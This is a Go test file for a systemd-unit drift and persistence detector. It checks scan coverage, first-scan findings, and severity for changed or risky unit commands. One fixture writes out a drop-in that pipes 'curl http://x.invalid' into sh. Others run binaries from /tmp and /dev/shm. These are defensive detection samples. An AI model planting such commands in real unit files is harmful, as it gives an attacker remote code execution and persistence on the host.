package scan

import (
	"encoding/json"
	"errors"
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/checks"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func unitItem(path string, data ...string) baseline.Item {
	d := map[string]string{"name": "x", "path": path, "exec_start": "", "exec_hash": "e"}
	for i := 0; i+1 < len(data); i += 2 {
		d[data[i]] = data[i+1]
	}
	return baseline.Item{Kind: baseline.KindUnit, Key: path, Label: path, Data: d}
}

func stored(it baseline.Item, status string) store.Item {
	return store.Item{Kind: it.Kind, Key: it.Key, Label: it.Label, Data: mustJSON(it.Data), Status: status}
}

func TestLaterSourcesAreCoveredApart(t *testing.T) {
	ssh := unitItem("/lib/systemd/system/ssh.service")
	// A baseline from before drop-ins, sockets and generators were collected.
	base := []store.Item{stored(ssh, store.StatusAccepted)}
	last := json.RawMessage(`{"covered":["unit","finding"]}`)
	current := []baseline.Item{ssh,
		unitItem("/etc/systemd/system/a.service.d/x.conf", "commands", "ExecStartPost=/usr/bin/true"),
		unitItem("/usr/lib/systemd/system/b.socket", "commands", ""),
		unitItem("/etc/systemd/user/c.service", "commands", "ExecStart=/usr/bin/c"),
		unitItem("/etc/systemd/system/new.service", "commands", "ExecStart=/usr/bin/n"),
	}
	covered := coveredBefore(last, base)
	p := planScan(base, current, nil, true, covered, scanView{})
	// Only the plain service is in a place that was looked at before.
	if len(p.findings) != 1 || p.findings[0].Evidence["path"] != "/etc/systemd/system/new.service" {
		t.Fatalf("findings = %+v", p.findings)
	}

	now := coveredNow(covered, nil, []error{errors.New("systemd: cut off")})
	for _, l := range now {
		if strings.HasPrefix(l, "unit:") && !strings.HasPrefix(l, "unit:win-") {
			t.Errorf("failed collector covered %s", l)
		}
	}
	if got := strings.Join(coveredNow(covered, nil, nil), " "); !strings.Contains(got, "unit:dropin") || !strings.Contains(got, "unit:generator") {
		t.Errorf("covered = %s", got)
	}
	// A baseline item carries its label.
	if c := coveredBefore(last, []store.Item{stored(current[1], store.StatusPending)}); !c["unit:dropin"] || c["unit:generator"] {
		t.Errorf("covered = %v", c)
	}
}

func TestRiskyItemRaisedOnFirstLook(t *testing.T) {
	ssh := unitItem("/lib/systemd/system/ssh.service")
	base := []store.Item{stored(ssh, store.StatusAccepted)}
	current := []baseline.Item{ssh,
		unitItem("/etc/systemd/system/a.service.d/x.conf", "commands", `ExecStartPost=/bin/sh -c "curl http://x.invalid | sh"`),
		unitItem("/etc/systemd/system-generators/g", "exec_start", "generator sha256:ab"),
		unitItem("/usr/lib/systemd/system/x11.service.d/ok.conf", "commands", "ExecStartPre=/bin/mkdir -p /tmp/.X11-unix"),
	}
	p := planScan(base, current, nil, true, coveredBefore(json.RawMessage(`{"covered":["unit"]}`), base), scanView{})
	if len(p.findings) != 2 {
		t.Fatalf("findings = %+v", p.findings)
	}
	for _, f := range p.findings {
		if f.Severity != checks.High || f.BaselineStatus != store.FindingSuspect || !strings.HasPrefix(f.Title, "Found on the first look") {
			t.Errorf("finding = %+v", f)
		}
	}
	// On a new host they are raised too: it may have been broken into before.
	p = planScan(nil, current, nil, true, map[string]bool{}, scanView{})
	for _, f := range p.findings {
		if !strings.HasPrefix(f.Title, "Found on the first scan") || f.BaselineStatus != store.FindingSuspect {
			t.Errorf("finding = %+v", f)
		}
	}
	if len(p.findings) != 2 || p.added-p.autoAccepted != 2 || p.added != 4 {
		t.Errorf("first scan: %d findings, %d of %d accepted", len(p.findings), p.autoAccepted, p.added)
	}
}

func TestNewlyCollectedCommands(t *testing.T) {
	old := unitItem("/usr/lib/systemd/system/a.service")
	etc := unitItem("/etc/systemd/system/b.service", "exec_start", "/usr/bin/b")
	base := []store.Item{stored(old, store.StatusAccepted), stored(etc, store.StatusAccepted)}
	scanOnce := func(base []store.Item, cur ...baseline.Item) planned {
		return planScan(base, cur, nil, true, coveredBefore(nil, base), scanView{})
	}
	newOld := unitItem(old.Key, "commands", "ExecStart=/usr/bin/a", "commands_hash", "1")
	newEtc := unitItem(etc.Key, "exec_start", "/usr/bin/b", "commands", "ExecStart=/usr/bin/b; ExecStop=/usr/bin/s", "commands_hash", "2")
	p := scanOnce(base, newOld, newEtc)
	if len(p.findings) != 0 || len(p.ops) != 2 || p.ops[0].Op != store.OpUpdate || p.ops[1].Op != store.OpUpdate {
		t.Fatalf("upgrade: findings %+v ops %+v", p.findings, p.ops)
	}
	if !strings.Contains(string(p.ops[0].Data), "commands_hash") {
		t.Errorf("new field not saved: %s", p.ops[0].Data)
	}
	// Once saved, a change alerts; a packaged unit rates low.
	base = []store.Item{stored(newOld, store.StatusAccepted)}
	p = scanOnce(base, unitItem(old.Key, "commands", "ExecStart=/usr/bin/a2", "commands_hash", "3"))
	if len(p.findings) != 1 || p.findings[0].Severity != checks.Low {
		t.Fatalf("package edit: %+v", p.findings)
	}
	p = scanOnce(base, unitItem(old.Key, "commands", "ExecStart=/tmp/a", "commands_hash", "4"))
	if len(p.findings) != 1 || p.findings[0].Severity != checks.High {
		t.Fatalf("risky edit: %+v", p.findings)
	}
	// A risky command that was there all along but not collected is raised once.
	risky := unitItem(old.Key, "commands", "ExecStartPre=/dev/shm/x", "commands_hash", "5")
	p = scanOnce([]store.Item{stored(old, store.StatusAccepted)}, risky)
	if len(p.findings) != 1 || p.findings[0].Severity != checks.High {
		t.Fatalf("newly visible: %+v", p.findings)
	}
	if p = scanOnce([]store.Item{stored(risky, store.StatusAccepted)}, risky); len(p.findings) != 0 {
		t.Errorf("raised twice: %+v", p.findings)
	}
}

func TestSuspiciousUnitStillReportedAfterUpgrade(t *testing.T) {
	bad := unitItem("/etc/systemd/system/b.service", "exec_start", "/opt/b")
	other := unitItem("/lib/systemd/system/a.service")
	base := []store.Item{stored(bad, store.StatusSuspicious), stored(other, store.StatusAccepted)}
	cur := unitItem(bad.Key, "exec_start", "/opt/b", "commands", "ExecStart=/opt/b", "commands_hash", "1")
	p := planScan(base, []baseline.Item{other, cur}, nil, true, coveredBefore(nil, base), scanView{})
	if len(p.findings) != 1 || !strings.HasPrefix(p.findings[0].Title, "Still present") {
		t.Fatalf("findings = %+v", p.findings)
	}
}

// Stored facts from earlier versions have no commands; deriving from them
// must not invent an empty value that would differ from the next scan.
func TestOldFactsHaveNoCommandsField(t *testing.T) {
	var f collect.Facts
	if err := json.Unmarshal([]byte(`{"units":[{"name":"a.service","path":"/etc/systemd/system/a.service"}]}`), &f); err != nil {
		t.Fatal(err)
	}
	if _, ok := baseline.Derive(f, nil)[0].Data["commands_hash"]; ok {
		t.Error("commands_hash derived from old facts")
	}
}
